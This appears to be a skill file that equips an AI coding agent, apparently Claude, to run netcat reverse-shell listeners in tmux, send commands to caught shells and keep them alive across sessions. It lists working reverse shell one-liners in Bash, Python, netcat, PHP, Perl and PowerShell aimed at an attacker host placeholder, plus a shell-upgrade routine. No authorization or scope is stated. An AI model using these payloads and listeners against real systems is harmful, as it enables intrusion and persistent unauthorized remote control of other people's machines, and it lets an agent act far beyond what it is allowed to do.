---
name: bb-shell
description: |
  Manage reverse shell listeners using tmux sessions.
  Start listeners, receive shells, send commands, and persist across sessions.
  Essential for maintaining access during exploitation.
argument-hint: "<action> [port] [--send <command>]"
allowed-tools:
  - Bash
  - Write
  - Read
  - TodoWrite
---

# Reverse Shell Manager

## Overview
Manage reverse shell connections using tmux for session persistence. This allows you to:
- Start netcat listeners in background tmux sessions
- Receive and manage multiple shell connections
- Send commands to active shells
- Persist shells across Claude sessions

## Actions

### Start Listener
Start a new tmux listener session:
```bash
# Create listener on specified port (default: 4444)
tmux new-session -d -s shell_<PORT> "nc -lvnp <PORT>"

# Verify listener is running
tmux ls | grep shell_
ss -tlnp | grep <PORT>
```

### List Sessions
View all active shell sessions:
```bash
tmux ls | grep -E "shell_|listener"
```

### Attach to Shell
Interact with an active shell:
```bash
# View current output (non-blocking)
tmux capture-pane -t shell_<PORT> -p | tail -50

# Send command to shell
tmux send-keys -t shell_<PORT> "<COMMAND>" Enter

# Wait and capture output
sleep 2 && tmux capture-pane -t shell_<PORT> -p | tail -30
```

### Kill Session
Terminate a shell session:
```bash
tmux kill-session -t shell_<PORT>
```

## Reverse Shell Payloads

### Bash
```bash
bash -i >& /dev/tcp/<LHOST>/<PORT> 0>&1
```

### Python
```python
python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("<LHOST>",<PORT>));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("/bin/bash")'
```

### Python Base64 (avoids escaping issues)
```bash
# Generate base64 payload - encode your python reverse shell
# Then run on target with: python3 -c "import base64;exec(base64.b64decode('<B64>'))"
```

### Netcat
```bash
nc <LHOST> <PORT> -e /bin/bash
# Or with mkfifo
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc <LHOST> <PORT> >/tmp/f
```

### PHP
```php
php -r '$sock=fsockopen("<LHOST>",<PORT>);$proc=proc_open("/bin/sh -i", array(0=>$sock, 1=>$sock, 2=>$sock),$pipes);'
```

### Perl
```perl
perl -e 'use Socket;$i="<LHOST>";$p=<PORT>;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");system("/bin/sh -i");};'
```

### PowerShell
```powershell
$c=New-Object Net.Sockets.TCPClient("<LHOST>",<PORT>);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$s.Write(([text.encoding]::ASCII).GetBytes($r),0,$r.Length)}
```

## Shell Upgrade

After catching shell, upgrade to full PTY:
```bash
# On target
python3 -c 'import pty;pty.spawn("/bin/bash")'
# Ctrl+Z to background
stty raw -echo; fg
export TERM=xterm
```

## Quick Reference

| Action | Command |
|--------|---------|
| Start listener | `tmux new-session -d -s shell_4444 "nc -lvnp 4444"` |
| Check output | `tmux capture-pane -t shell_4444 -p` |
| Send command | `tmux send-keys -t shell_4444 "id" Enter` |
| List sessions | `tmux ls` |
| Kill session | `tmux kill-session -t shell_4444` |
| Get your IP | `ip addr show tun0 \| grep -oP 'inet \K[\d.]+'` |
